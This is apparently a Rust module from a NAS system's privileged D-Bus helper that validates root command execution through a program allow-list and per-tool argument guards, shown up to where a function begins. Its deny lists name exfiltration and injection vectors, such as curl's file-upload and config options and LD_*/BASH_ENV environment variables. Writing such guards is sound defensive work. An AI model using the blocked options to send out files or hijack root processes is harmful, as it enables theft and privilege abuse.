//! 纯参数与路径守卫策略（仅依赖 std / serde_json / zbus::fdo，不依赖平台 syscall）。
//! 目标：服务端 `Execute` / `ExecutePipeline` / `WipeDevice` / `WriteFile` 共用同一套
//! 可独立单测的白名单规则；客户端 `linasd` 复用 `exec_timeout_secs` 对齐超时预算。

use std::path::Path;

use zbus::fdo;

pub const ARC_HARD_MIN_BYTES: u64 = 64 * 1024 * 1024;
/// `Execute` 默认服务端超时（秒）；长任务类型在 `exec_timeout_secs` 中显式放大。
pub const EXEC_DEFAULT_TIMEOUT_SECS: u64 = 300;
/// 客户端在服务端预算之外预留的连接/清理余量（秒）。
pub const CLIENT_TIMEOUT_MARGIN_SECS: u64 = 45;
pub const PIPELINE_TIMEOUT_SECS: u64 = 6 * 3600;
pub const WIPE_TIMEOUT_SECS: u64 = 12 * 3600;
pub const SLOT_WRITE_TIMEOUT_SECS: u64 = 2 * 3600;
pub const MAX_CAPTURE_BYTES: usize = 16 * 1024 * 1024;

/// 服务端针对每个程序的硬超时（秒）。`linasd` 客户端必须使用 `exec_timeout_secs + margin`，
/// 避免客户端先超时放弃而后台 root 进程仍在运行并继续持锁。
pub fn exec_timeout_secs(program: &str) -> u64 {
    match program {
        "clamscan" | "clamdscan" | "freshclam" | "rclone" | "ffmpeg" | "e2fsck" | "resize2fs"
        | "cp" | "mv" | "btrfs" | "mdadm" => 3600,
        "mkfs.btrfs" | "mkfs.ext4" | "mkfs.xfs" | "mkfs.exfat" | "mkfs.ntfs" => 900,
        "curl" => 60,
        _ => EXEC_DEFAULT_TIMEOUT_SECS,
    }
}

#[derive(Debug)]
pub enum PrivError {
    InvalidArgument(String),
    Io(String),
    Dependency(String),
}

impl std::fmt::Display for PrivError {
    fn fmt(&self, f: &mut std::fmt::Formatter<'_>) -> std::fmt::Result {
        match self {
            Self::InvalidArgument(message) | Self::Io(message) | Self::Dependency(message) => {
                f.write_str(message)
            }
        }
    }
}

impl std::error::Error for PrivError {}

impl From<PrivError> for fdo::Error {
    fn from(value: PrivError) -> Self {
        match value {
            PrivError::InvalidArgument(message) => fdo::Error::InvalidArgs(message),
            PrivError::Io(message) | PrivError::Dependency(message) => fdo::Error::Failed(message),
        }
    }
}

pub fn invalid<T>(msg: impl Into<String>) -> Result<T, PrivError> {
    Err(PrivError::InvalidArgument(msg.into()))
}

/// 通用 `Execute` 方法允许调用的程序清单。
///
/// 原则：不收 shell / sudo / python 等通用解释器；不收 `-c` 可执行任意 hook 的脚本入口；
/// `curl`/`rclone`/`k3s`/`systemd-run` 仅保留 `linasd` 实际业务所需形态并施加专项守卫。
pub const ALLOWED_PROGRAMS: &[&str] = &[
    // 存储 / 文件系统（`dd` 仅允许只读到 /dev/null 的探测，写盘走专用方法）
    "zpool",
    "zfs",
    "btrfs",
    "mkfs.btrfs",
    "mkfs.ext4",
    "mkfs.exfat",
    "mkfs.ntfs",
    "mkfs.xfs",
    "mkswap",
    "swapon",
    "swapoff",
    "partprobe",
    "blockdev",
    "blkid",
    "blkdiscard",
    "wipefs",
    "tune2fs",
    "e2fsck",
    "dumpe2fs",
    "resize2fs",
    "mdadm",
    "hdparm",
    "nvme",
    "smartctl",
    "ipmitool",
    "lsblk",
    "lsattr",
    "chattr",
    "setfacl",
    "sync",
    "dd",
    // 服务 / 网络 / 时间
    "systemctl",
    "hostnamectl",
    "timedatectl",
    "networkctl",
    "nft",
    "ip",
    "tc",
    "ss",
    "wg",
    "wg-quick",
    "iw",
    "wpa_cli",
    "dig",
    "ping",
    "traceroute",
    "sshd",
    "ssh-keygen",
    "ssh-keyscan",
    "certbot",
    "journalctl",
    "nginx",
    // 共享 / 应用 / 虚拟化
    "smbcontrol",
    "smbpasswd",
    "smbstatus",
    "testparm",
    "exportfs",
    "showmount",
    "targetcli",
    "qemu-img",
    "ffmpeg",
    // 账户 / 安全
    "useradd",
    "usermod",
    "userdel",
    "chpasswd",
    "openssl",
    // 基础文件操作（受 `guard_file_op` 的选项-值配对与路径守卫约束）
    "chown",
    "chmod",
    "mkdir",
    "mv",
    "rm",
    "cp",
    "ln",
    "test",
    // 挂载 / 防病毒 / UPS 状态探测
    "mount",
    "umount",
    "findmnt",
    "clamscan",
    "clamdscan",
    "freshclam",
    "upsc",
    "uname",
    // LINAS 自带助手
    "linas-rollback-finalize",
    "linas-package-install",
    "linas-dns-update",
    // 受限透传（全部有专项参数守卫）
    "curl",
    "rclone",
    "k3s",
    "systemd-run",
];

// ---------------------------------------------------------------------------
// 通用选项解析（选项-值配对）
// ---------------------------------------------------------------------------

#[derive(Debug, Clone, PartialEq, Eq)]
pub enum OptItem {
    Flag(String),
    OptVal(String, String),
    Pos(String),
}

/// 解析短选项（可组合无值短选项，如 `-rf`；带值短选项必须独立出现，如 `-m 0755`）
/// 与白名单长选项（`--flag`、`--opt value`、`--opt=value`）。
/// 遇到独立的 `--` 后所有参数均视为位置参数。
pub fn parse_opts(
    args: &[String],
    short_flags: &str,
    short_vals: &str,
    long_flags: &[&str],
    long_vals: &[&str],
) -> Result<Vec<OptItem>, PrivError> {
    let mut out = Vec::with_capacity(args.len());
    let mut i = 0usize;
    let mut after_ddash = false;
    while i < args.len() {
        let a = &args[i];
        if a.contains('\0') {
            return invalid("参数包含 NUL 字节");
        }
        if after_ddash || a == "-" || !a.starts_with('-') {
            out.push(OptItem::Pos(a.clone()));
            i += 1;
            continue;
        }
        if a == "--" {
            after_ddash = true;
            i += 1;
            continue;
        }
        if let Some(long) = a.strip_prefix("--") {
            let (key, inline) = match long.split_once('=') {
                Some((k, v)) => (k.to_string(), Some(v.to_string())),
                None => (long.to_string(), None),
            };
            if long_flags.contains(&key.as_str()) {
                if inline.is_some() {
                    return invalid(format!("选项 --{key} 不接受值"));
                }
                out.push(OptItem::Flag(format!("--{key}")));
            } else if long_vals.contains(&key.as_str()) {
                let val = match inline {
                    Some(v) => v,
                    None => {
                        i += 1;
                        match args.get(i) {
                            Some(v) if !v.is_empty() => v.clone(),
                            _ => return invalid(format!("选项 --{key} 缺少参数值")),
                        }
                    }
                };
                out.push(OptItem::OptVal(format!("--{key}"), val));
            } else {
                return invalid(format!("长选项 --{key} 不在白名单内"));
            }
            i += 1;
            continue;
        }
        let body = &a[1..];
        let mut chars = body.chars();
        let first = chars.next().unwrap_or_default();
        if short_vals.contains(first) {
            if chars.as_str().is_empty() {
                i += 1;
                let Some(v) = args.get(i) else {
                    return invalid(format!("选项 -{first} 缺少参数值"));
                };
                if v.is_empty() {
                    return invalid(format!("选项 -{first} 参数值不能为空"));
                }
                out.push(OptItem::OptVal(format!("-{first}"), v.clone()));
            } else {
                // 形如 `-n0755` 的粘连形式：剩余部分作为值，前提是剩余部分不是其它选项组合歧义。
                out.push(OptItem::OptVal(
                    format!("-{first}"),
                    chars.as_str().to_string(),
                ));
            }
            i += 1;
            continue;
        }
        if body.chars().all(|c| short_flags.contains(c)) {
            out.push(OptItem::Flag(a.clone()));
            i += 1;
            continue;
        }
        return invalid(format!("短选项 {a} 不在白名单内"));
    }
    Ok(out)
}

fn positionals(items: &[OptItem]) -> Vec<&str> {
    items
        .iter()
        .filter_map(|it| match it {
            OptItem::Pos(s) => Some(s.as_str()),
            _ => None,
        })
        .collect()
}

fn opt_values<'a>(items: &'a [OptItem], names: &[&str]) -> Vec<&'a str> {
    items
        .iter()
        .filter_map(|it| match it {
            OptItem::OptVal(k, v)
                if names.contains(&k.trim_start_matches('-')) || names.contains(&k.as_str()) =>
            {
                Some(v.as_str())
            }
            _ => None,
        })
        .collect()
}

/// WebDAV bind 视图目录名：与 `linasd` 侧 `valid_share_name` 完全一致，禁止点前缀与路径分隔符。
pub fn validate_webdav_binding_name(name: &str) -> Result<(), PrivError> {
    if name.is_empty() || name.len() > 64 || name.starts_with('.') {
        return invalid("WebDAV 绑定名称长度或首字符不合法");
    }
    if !name
        .chars()
        .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
    {
        return invalid("WebDAV 绑定名称仅允许 ASCII 字母、数字、_、-、.");
    }
    Ok(())
}

/// WebDAV bind 源目录：必须是 `/mnt/<...>` 或 `/system-data/<...>` 下的干净非根本身路径。
pub fn validate_webdav_source_path(path: &str) -> Result<(), PrivError> {
    if !clean_abs_path(path) || path.contains("//") || path.ends_with('/') || path.contains("/./") {
        return invalid("WebDAV 源路径不是干净的绝对路径");
    }
    let rest = path
        .strip_prefix("/mnt/")
        .or_else(|| path.strip_prefix("/system-data/"))
        .ok_or_else(|| {
            PrivError::InvalidArgument("WebDAV 源路径必须位于 /mnt/ 或 /system-data/ 下".into())
        })?;
    if rest.is_empty()
        || rest
            .split('/')
            .any(|seg| seg.is_empty() || seg == "." || seg == "..")
    {
        return invalid("WebDAV 源路径不能是存储根本身或包含特殊段");
    }
    Ok(())
}

fn clean_abs_path(path: &str) -> bool {
    path.starts_with('/')
        && !path.contains('\0')
        && !path.contains('\\')
        && !path.split('/').any(|seg| seg == "..")
        && path.len() <= 4096
}

pub fn allowed_mutable_path(path: &str) -> bool {
    const DATA: &[&str] = &[
        "/system-data/",
        "/mnt/",
        "/var/lib/linas/",
        "/run/linas/",
        "/var/lib/libvirt/images/",
        "/var/cache/minidlna/",
        "/var/www/linas-acme/",
    ];
    const CONFIG: &[&str] = &[
        "/etc/linas/",
        "/etc/nut/",
        "/etc/netatalk/",
        "/etc/systemd/network/",
        "/etc/nginx/",
        "/etc/samba/linas/",
        "/etc/exports.d/",
        "/etc/wireguard/",
        "/etc/ssh/sshd_config.d/",
        "/etc/ssh/authorized_keys.d/",
        "/etc/sysctl.d/",
        "/etc/letsencrypt/",
        "/etc/systemd/resolved.conf.d/",
        "/etc/nfs.conf.d/",
        "/boot/efi/EFI/LINUX/",
        "/boot/efi/loader/",
        "/etc/hostname",
        "/etc/hosts",
        "/etc/resolv.conf",
        "/run/sshd",
    ];
    if !clean_abs_path(path) {
        return false;
    }
    DATA.iter().chain(CONFIG.iter()).any(|prefix| {
        let trimmed = prefix.trim_end_matches('/');
        path == trimmed || path.starts_with(prefix)
    }) || matches!(path, "/etc/nftables.conf" | "/etc/minidlna.conf")
}

// ---------------------------------------------------------------------------
// 各领域守卫
// ---------------------------------------------------------------------------

pub fn guard_systemctl(args: &[String]) -> Result<(), PrivError> {
    const SUBCOMMANDS: &[&str] = &[
        "start",
        "stop",
        "restart",
        "reload",
        "try-reload-or-restart",
        "reload-or-restart",
        "enable",
        "disable",
        "mask",
        "unmask",
        "daemon-reload",
        "kill",
        "show",
        "is-active",
        "is-enabled",
        "is-failed",
        "list-units",
        "list-unit-files",
        "status",
        "reset-failed",
        "reboot",
        "poweroff",
        "suspend",
        "hibernate",
        "isolate",
    ];
    let items = parse_opts(
        args,
        "q",
        "pt",
        &[
            "now",
            "no-block",
            "no-pager",
            "no-legend",
            "no-reload",
            "no-ask-password",
            "plain",
            "all",
            "full",
            "system",
            "quiet",
        ],
        &["property", "type", "state"],
    )?;
    if args.iter().any(|a| {
        [
            "--root",
            "--host",
            "--machine",
            "--image",
            "--preset-mode",
            "-H",
            "-M",
        ]
        .iter()
        .any(|b| a == b || a.starts_with(&format!("{b}=")))
    }) {
        return invalid("systemctl 不允许指定远程/root 目标或预设模式");
    }
    let pos = positionals(&items);
    let Some(sub) = pos.first().copied() else {
        return invalid("systemctl 缺少子命令");
    };
    if !SUBCOMMANDS.contains(&sub) {
        return invalid(format!("systemctl 子命令 {sub} 不在白名单内"));
    }
    for unit in &pos[1..] {
        if unit.starts_with('-')
            || unit.contains('/')
            || !unit
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '@' | '.' | '_' | '-'))
        {
            return invalid(format!(
                "systemctl unit 名 {unit} 非法（禁止路径形式 unit）"
            ));
        }
    }
    if sub == "isolate" {
        for target in &pos[1..] {
            if !matches!(*target, "multi-user.target" | "graphical.target") {
                return invalid("systemctl isolate 仅允许 multi-user.target 或 graphical.target");
            }
        }
    }
    for prop in opt_values(&items, &["p", "property"]) {
        if !prop.chars().all(|c| c.is_ascii_alphanumeric()) || prop.is_empty() {
            return invalid("systemctl -p 属性名非法");
        }
    }
    Ok(())
}

fn valid_unit_suffix(rest: &str) -> bool {
    !rest.is_empty()
        && rest.len() <= 120
        && rest
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
        && !rest.starts_with('.')
        && !rest.contains("..")
}

fn safe_env_assignment(s: &str) -> bool {
    let Some((k, v)) = s.split_once('=') else {
        return false;
    };
    if k.is_empty()
        || !k
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_alphabetic() || c == '_')
        || !k.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    {
        return false;
    }
    let upper = k.to_ascii_uppercase();
    if upper.starts_with("LD_")
        || upper.starts_with("PYTHON")
        || upper.starts_with("PERL")
        || matches!(
            upper.as_str(),
            "BASH_ENV"
                | "ENV"
                | "SHELLOPTS"
                | "BASHOPTS"
                | "RUBYOPT"
                | "NODE_OPTIONS"
                | "IFS"
                | "PROMPT_COMMAND"
        )
    {
        return false;
    }
    match k {
        "PATH" => matches!(
            v,
            "/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin"
                | "/usr/bin:/bin"
                | "/usr/sbin:/usr/bin"
        ),
        "HOME" => v.starts_with("/system-data") || v.starts_with("/home/") || v == "/root",
        _ => !v.contains('\0') && !v.contains('\n') && v.len() <= 2048,
    }
}

pub fn guard_systemd_run(args: &[String]) -> Result<(), PrivError> {
    if args.len() > 128 || args.iter().any(|a| a.len() > 16384 || a.contains('\0')) {
        return invalid("systemd-run 参数数量或长度超限");
    }
    // 先解析 unit 名，确定命令形态。
    let mut unit_name: Option<&str> = None;
    let mut idx = 0usize;
    while idx < args.len() {
        let a = &args[idx];
        if a == "--unit" {
            let Some(v) = args.get(idx + 1) else {
                return invalid("systemd-run --unit 缺少值");
            };
            unit_name = Some(v.as_str());
            idx += 2;
            continue;
        }
        if let Some(rest) = a.strip_prefix("--unit=") {
            unit_name = Some(rest);
        }
        idx += 1;
    }
    let Some(unit) = unit_name else {
        return invalid("systemd-run 必须显式指定 --unit");
    };
    let is_task = unit
        .strip_prefix("linas-task-")
        .is_some_and(valid_unit_suffix);
    let is_rollback = unit
        .strip_prefix("linas-rollback-finalize-")
        .is_some_and(valid_unit_suffix);
    if !is_task && !is_rollback {
        return invalid("systemd-run 仅允许 linas-task-* 或 linas-rollback-finalize-* 单元");
    }

    let mut i = 0usize;
    while i < args.len() {
        let a = &args[i];
        if a == "/bin/sh" || a.starts_with("/usr/lib/linas/linas-rollback-finalize") {
            break;
        }
        if let Some(rest) = a.strip_prefix("--unit=") {
            let _ = rest;
            i += 1;
        } else if a == "--unit" {
            i += 2;
        } else if matches!(a.as_str(), "--collect" | "--no-block" | "--quiet") {
            i += 1;
        } else if a == "--service-type" || a.starts_with("--service-type=") {
            let val = if let Some(v) = a.strip_prefix("--service-type=") {
                v.to_string()
            } else {
                i += 1;
                args.get(i).cloned().unwrap_or_default()
            };
            if val != "exec" {
                return invalid("systemd-run --service-type 仅允许 exec");
            }
            i += 1;
        } else if a == "--on-active" || a.starts_with("--on-active=") {
            let val = if let Some(v) = a.strip_prefix("--on-active=") {
                v.to_string()
            } else {
                i += 1;
                args.get(i).cloned().unwrap_or_default()
            };
            if !val.chars().all(|c| c.is_ascii_digit())
                || val.parse::<u64>().unwrap_or(0) == 0
                || val.parse::<u64>().unwrap_or(0) > 3600
            {
                return invalid("systemd-run --on-active 仅允许 1–3600 秒整数");
            }
            if !is_rollback {
                return invalid("systemd-run --on-active 仅用于回滚收尾单元");
            }
            i += 1;
        } else if a == "--uid" || a == "--gid" || a.starts_with("--uid=") || a.starts_with("--gid=")
        {
            let val = if let Some((_, v)) = a.split_once('=') {
                v.to_string()
            } else {
                i += 1;
                args.get(i).cloned().unwrap_or_default()
            };
            if !matches!(val.as_str(), "0" | "linas") {
                return invalid("systemd-run uid/gid 仅允许 root(0) 或 linas");
            }
            i += 1;
        } else if a == "--property"
            || a.starts_with("--property=")
            || a == "-p"
            || a.starts_with("-p=")
        {
            let prop = if let Some((_, v)) = a.split_once('=') {
                v.to_string()
            } else {
                i += 1;
                args.get(i).cloned().unwrap_or_default()
            };
            guard_transient_property(&prop, is_task)?;
            i += 1;
        } else if a == "--setenv" || a.starts_with("--setenv=") {
            let env = if let Some(v) = a.strip_prefix("--setenv=") {
                v.to_string()
            } else {
                i += 1;
                args.get(i).cloned().unwrap_or_default()
            };
            if !safe_env_assignment(&env) {
                return invalid(format!(
                    "systemd-run 环境变量不允许: {}",
                    env.split_once('=').map(|x| x.0).unwrap_or(&env)
                ));
            }
            i += 1;
        } else {
            return invalid(format!("systemd-run 选项 {a} 不在白名单内"));
        }
    }

    if is_task {
        if i + 3 != args.len()
            || args[i] != "/bin/sh"
            || args[i + 1] != "-c"
            || args[i + 2].trim().is_empty()
        {
            return invalid("systemd-run 任务单元尾部必须为 /bin/sh -c <非空命令>");
        }
    } else {
        if i >= args.len() || args[i] != "/usr/lib/linas/linas-rollback-finalize" {
            return invalid("回滚收尾单元仅允许执行 linas-rollback-finalize");
        }
        let extra = &args[i + 1..];
        if !extra.is_empty() && extra != ["--reboot"] {
            return invalid("linas-rollback-finalize 参数仅允许 --reboot");
        }
    }
    Ok(())
}

fn guard_transient_property(prop: &str, is_task: bool) -> Result<(), PrivError> {
    let Some((k, v)) = prop.split_once('=') else {
        return invalid("systemd-run --property 必须为 key=value 形式");
    };
    match k {
        "RuntimeMaxSec" if is_task => {
            if v.chars().all(|c| c.is_ascii_digit())
                && v.parse::<u64>().unwrap_or(0) >= 1
                && v.parse::<u64>().unwrap_or(u64::MAX) <= 86400
            {
                Ok(())
            } else {
                invalid("RuntimeMaxSec 必须为 1–86400 秒")
            }
        }
        "TimeoutStopSec" => {
            if v.chars().all(|c| c.is_ascii_digit())
                && v.parse::<u64>().unwrap_or(0) >= 1
                && v.parse::<u64>().unwrap_or(u64::MAX) <= 300
            {
                Ok(())
            } else {
                invalid("TimeoutStopSec 必须为 1–300 秒")
            }
        }
        "StandardOutput" | "StandardError" if is_task => {
            if matches!(v, "null" | "journal")
                || v.strip_prefix("append:").is_some_and(|p| {
                    p.strip_prefix("/run/linas/task-runs/").is_some_and(|name| {
                        !name.is_empty()
                            && name.ends_with(".log")
                            && name[..name.len() - 4]
                                .chars()
                                .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
                    })
                })
            {
                Ok(())
            } else {
                invalid(format!("{k} 目标不合法"))
            }
        }
        _ => invalid(format!("systemd-run 属性 {k} 不在白名单内")),
    }
}

/// ipmitool 仅允许只读传感器/机箱查询，拒绝 shell/文件写入/访问 BMC 配置。
pub fn guard_ipmitool(args: &[String]) -> Result<(), PrivError> {
    if args.is_empty() {
        return invalid("ipmitool 缺少子命令");
    }
    let allowed = match args.first().map(String::as_str).unwrap_or("") {
        "sensor" => true,
        "chassis" => matches!(args.get(1).map(String::as_str), Some("status" | "power" | "identify")),
        "mc" | "fru" | "sdr" => args.iter().all(|a| !a.contains('/') && !a.contains('\0')),
        _ => false,
    };
    if !allowed {
        return invalid("ipmitool 仅允许只读 sensor/chassis status/mc/fru/sdr 查询");
    }
    if args.len() > 8 {
        return invalid("ipmitool 参数过多");
    }
    Ok(())
}

/// smartctl 仅允许查询（-H/-A/-i/-l/-j/-n standby）与启动自检（-t short/long/conveyance/offline），禁止改配置/刷写。
pub fn guard_smartctl(args: &[String]) -> Result<(), PrivError> {
    if args.is_empty() {
        return invalid("smartctl 缺少参数");
    }
    let mut i = 0usize;
    let mut devices = Vec::new();
    let mut selftest_kind = false;
    while i < args.len() {
        let a = &args[i];
        if a.contains('\0') || a.len() > 256 {
            return invalid("smartctl 参数非法");
        }
        if a == "-n" {
            let v = args.get(i + 1).ok_or_else(|| PrivError::InvalidArgument("smartctl -n 缺少值".into()))?;
            let ok = v
                .strip_prefix("standby,")
                .is_some_and(|n| !n.is_empty() && n.chars().all(|c| c.is_ascii_digit()));
            if !ok {
                return invalid(format!("smartctl -n 值非法: {v}"));
            }
            i += 2;
            continue;
        }
        if a == "-t" {
            let v = args.get(i + 1).ok_or_else(|| PrivError::InvalidArgument("smartctl -t 缺少值".into()))?;
            if !matches!(v.as_str(), "short" | "long" | "conveyance" | "offline") {
                return invalid("smartctl -t 仅允许 short/long/conveyance/offline");
            }
            selftest_kind = true;
            i += 2;
            continue;
        }
        if a == "-l" {
            let v = args.get(i + 1).ok_or_else(|| PrivError::InvalidArgument("smartctl -l 缺少值".into()))?;
            if !matches!(v.as_str(), "selftest" | "error" | "xerror" | "selective" | "sat" | "drive") {
                return invalid(format!("smartctl -l 类型 {v} 不在白名单内"));
            }
            i += 2;
            continue;
        }
        if a.starts_with('-') {
            if matches!(a.as_str(), "-H" | "-A" | "-i" | "-j" | "-a") {
                i += 1;
                continue;
            }
            return invalid(format!("smartctl 选项 {a} 不在白名单内"));
        }
        if a.starts_with("/dev/") && clean_abs_path(a) && !a.contains('@') {
            devices.push(a.clone());
            i += 1;
            continue;
        }
        return invalid(format!("smartctl 位置参数 {a} 非法"));
    }
    if devices.len() != 1 {
        return invalid("smartctl 必须且只能指定一个 /dev 设备");
    }
    let _ = selftest_kind;
    Ok(())
}

pub fn guard_mount(program: &str, args: &[String]) -> Result<(), PrivError> {
    const ALLOWED_FSTYPES: &[&str] = &[
        "ext4", "xfs", "btrfs", "exfat", "ntfs", "ntfs3", "vfat", "configfs", "nfs", "nfs4",
        "cifs", "zfs", "iso9660", "udf",
    ];
    let mut has_fstype = false;
    for (i, a) in args.iter().enumerate() {
        if a == "-t" {
            let fs = args.get(i + 1).map(String::as_str).unwrap_or("");
            if !ALLOWED_FSTYPES.contains(&fs) {
                return invalid(format!("mount 文件系统类型 {fs} 不在白名单内"));
            }
            has_fstype = true;
        }
    }
    if program == "mount" && !has_fstype {
        return invalid("mount 必须显式指定 -t <文件系统类型>");
    }
    let forbidden_options = [
        "bind",
        "rbind",
        "move",
        "remount",
        "make-unbindable",
        "make-private",
        "make-slave",
        "make-shared",
    ];
    for (i, a) in args.iter().enumerate() {
        if a == "-o" {
            let options = args.get(i + 1).map(String::as_str).unwrap_or("");
            if options.split(',').any(|opt| {
                let key = opt.trim().split('=').next().unwrap_or("");
                forbidden_options.contains(&key) || key.starts_with("make-")
            }) {
                return invalid("mount 选项包含不允许的绑定/移动挂载");
            }
        }
        if matches!(a.as_str(), "-t" | "-o") {
            continue;
        }
        if a.starts_with('/')
            && matches!(
                a.as_str(),
                "/" | "/etc"
                    | "/usr"
                    | "/boot"
                    | "/bin"
                    | "/sbin"
                    | "/lib"
                    | "/lib64"
                    | "/root"
                    | "/proc"
                    | "/sys"
                    | "/dev"
                    | "/var"
            )
        {
            return invalid("mount/umount 不允许以根目录或系统目录为源/目标");
        }
        if a.starts_with('/') && !clean_abs_path(a) {
            return invalid("mount/umount 路径非法");
        }
    }
    for a in args {
        if a == "--" || a.starts_with("--") {
            return invalid("mount/umount 不允许长选项");
        }
    }
    Ok(())
}

pub fn guard_curl(args: &[String]) -> Result<(), PrivError> {
    let items = parse_opts(
        args,
        "sSfkL",
        "mowHdX",
        &[
            "silent",
            "show-error",
            "fail",
            "location",
            "insecure",
            "compressed",
        ],
        &[
            "max-time",
            "connect-timeout",
            "output",
            "write-out",
            "header",
            "data",
            "data-binary",
            "data-raw",
            "url",
            "request",
        ],
    )?;
    let mut has_timeout = false;
    for v in opt_values(&items, &["m", "max-time"]) {
        let secs = v
            .parse::<u64>()
            .map_err(|_| PrivError::InvalidArgument("curl --max-time 必须为整数秒".into()))?;
        if !(1..=60).contains(&secs) {
            return invalid("curl --max-time 必须在 1–60 秒");
        }
        has_timeout = true;
    }
    for v in opt_values(&items, &["connect-timeout"]) {
        let secs = v.parse::<u64>().map_err(|_| {
            PrivError::InvalidArgument("curl --connect-timeout 必须为整数秒".into())
        })?;
        if !(1..=60).contains(&secs) {
            return invalid("curl --connect-timeout 必须在 1–60 秒");
        }
    }
    let _ = has_timeout;
    for out in opt_values(&items, &["o", "output"]) {
        if out != "/dev/null" && out != "-" {
            return invalid("curl -o 仅允许 /dev/null 或标准输出");
        }
    }
    for data in opt_values(&items, &["d", "data", "data-binary", "data-raw"]) {
        if data.starts_with('@') && data != "@-" {
            return invalid("curl 数据参数不允许读取本地文件（仅允许 @- 标准输入）");
        }
    }
    for a in &items {
        if let OptItem::Pos(url) = a {
            if !(url.starts_with("http://") || url.starts_with("https://")) {
                return invalid("curl 位置参数 URL 必须使用 http:// 或 https://");
            }
        }
        if let OptItem::OptVal(k, v) = a {
            if k == "--url" && !(v.starts_with("http://") || v.starts_with("https://")) {
                return invalid("curl --url 仅允许 http/https");
            }
        }
    }
    // 显式兜底拦截已知危险长选项（即便未来扩展 parse_opts 白名单也不会漏掉语义检查）。
    for raw in args {
        for bad in [
            "--config",
            "-K",
            "--upload-file",
            "-T",
            "--form",
            "-F",
            "--proto",
            "--proto-redir",
            "--unix-socket",
            "--output-dir",
        ] {
            if raw == bad || raw.starts_with(&format!("{bad}=")) {
                return invalid(format!("curl 参数 {bad} 被安全策略拒绝"));
            }
        }
        if raw.starts_with("-K") && raw.len() > 2
            || raw.starts_with("-T") && raw.len() > 2
            || raw.starts_with("-F") && raw.len() > 2
        {
            return invalid("curl -K/-T/-F 粘连参数被安全策略拒绝");
        }
    }
    Ok(())
}

fn valid_linux_username(name: &str) -> bool {
    !name.is_empty()
        && name.len() <= 64
        && name != "root"
        && (name
            .chars()
            .next()
            .is_some_and(|c| c.is_ascii_lowercase() || c == '_'))
        && name
            .chars()
            .all(|c| c.is_ascii_lowercase() || c.is_ascii_digit() || c == '_' || c == '-')
        && !name.ends_with('$')
}

pub fn guard_account(program: &str, args: &[String]) -> Result<(), PrivError> {
    if args.iter().any(|a| {
        matches!(a.as_str(), "-p" | "--password" | "-R" | "--root")
            || a.starts_with("--password=")
            || a.starts_with("--root=")
    }) {
        return invalid("账户程序不允许明文口令参数或 -R/--root 选项");
    }
    match program {
        "useradd" | "usermod" => {
            let items = parse_opts(
                args,
                "mMNLaU",
                "ugGsdc",
                &[
                    "create-home",
                    "no-create-home",
                    "no-user-group",
                    "lock",
                    "unlock",
                ],
                &["uid", "gid", "groups", "home", "shell", "comment"],
            )?;
            let pos = positionals(&items);
            if pos.len() != 1 || !valid_linux_username(pos[0]) {
                return invalid("useradd/usermod 必须恰好给定一个合法普通用户名");
            }
            for home in opt_values(&items, &["d", "home"]) {
                if !(home.starts_with("/system-data/") || home.starts_with("/home/"))
                    || home.contains("..")
                {
                    return invalid("用户家目录必须位于 /system-data/ 或 /home/ 下");
                }
            }
            for shell in opt_values(&items, &["s", "shell"]) {
                if !matches!(
                    shell,
                    "/usr/sbin/nologin"
                        | "/sbin/nologin"
                        | "/bin/sh"
                        | "/bin/bash"
                        | "/usr/bin/bash"
                        | "/usr/bin/zsh"
                ) {
                    return invalid("登录 shell 不在允许列表内");
                }
            }
        }
        "userdel" => {
            if args
                .iter()
                .any(|a| matches!(a.as_str(), "-r" | "--remove" | "-f" | "--force"))
            {
                return invalid("拒绝 userdel -r/-f 删除家目录或强制删除");
            }
            if args.len() != 1 || !valid_linux_username(&args[0]) {
                return invalid("userdel 用户名非法（禁止系统保留名与额外选项）");
            }
        }
        "chpasswd" => {
            for a in args {
                if !matches!(
                    a.as_str(),
                    "-e" | "-c" | "SHA512" | "sha512" | "YESCRYPT" | "yescrypt"
                ) {
                    return invalid("chpasswd 仅允许 -e 或指定散列算法参数（口令必须走 stdin）");
                }
            }
        }
        _ => return invalid("非账户管理程序"),
    }
    Ok(())
}

fn valid_acl_subject(subject: &str) -> bool {
    if subject.chars().all(|c| c.is_ascii_digit()) && !subject.is_empty() {
        return true;
    }
    let mut chars = subject.chars();
    let Some(first) = chars.next() else {
        return false;
    };
    let len = subject.chars().count();
    if !(1..=32).contains(&len) || !(first.is_ascii_alphabetic() || first == '_') {
        return false;
    }
    chars.all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | '.'))
}

fn valid_acl_spec(spec: &str) -> bool {
    let body = spec
        .strip_prefix("d:")
        .or_else(|| spec.strip_prefix("default:"))
        .unwrap_or(spec);
    let parts: Vec<&str> = body.split(':').collect();
    if parts.len() != 3 {
        return false;
    }
    let (tag, subject, perms) = (parts[0], parts[1], parts[2]);
    let perm_ok = perms.len() == 3 && {
        let b = perms.as_bytes();
        (b[0] == b'r' || b[0] == b'-')
            && (b[1] == b'w' || b[1] == b'-')
            && (b[2] == b'x' || b[2] == b'-')
    };
    if !perm_ok {
        return false;
    }
    match tag {
        "m" => subject.is_empty(),
        "u" | "g" => subject.is_empty() || valid_acl_subject(subject),
        _ => false,
    }
}

/// `setfacl` 仅允许非递归 `-m` 修改 `/mnt/` 下数据集路径的 POSIX ACL，拒绝 `-R`/`-b`/任意系统路径。
pub fn guard_setfacl(args: &[String]) -> Result<(), PrivError> {
    if args.len() < 3 || args.len() % 2 == 0 {
        return invalid("setfacl 参数必须为若干 (-m, ACL规格) 加一个路径");
    }
    let path = &args[args.len() - 1];
    let segs: Vec<&str> = path.split('/').collect();
    if !path.starts_with("/mnt/")
        || segs.len() < 4
        || segs[1..]
            .iter()
            .any(|seg| seg.is_empty() || *seg == ".." || *seg == ".")
        || path.contains('\n')
        || path.contains('\r')
    {
        return invalid("setfacl 路径必须位于 /mnt/ 下的具体目录/文件且不含 .. 段");
    }
    for pair in args[..args.len() - 1].chunks_exact(2) {
        if pair[0] != "-m" || !valid_acl_spec(&pair[1]) {
            return invalid("setfacl 仅允许 -m 及合法的 u:/g:/m: ACL 规格");
        }
    }
    Ok(())
}

fn guard_file_op(program: &str, args: &[String]) -> Result<(), PrivError> {
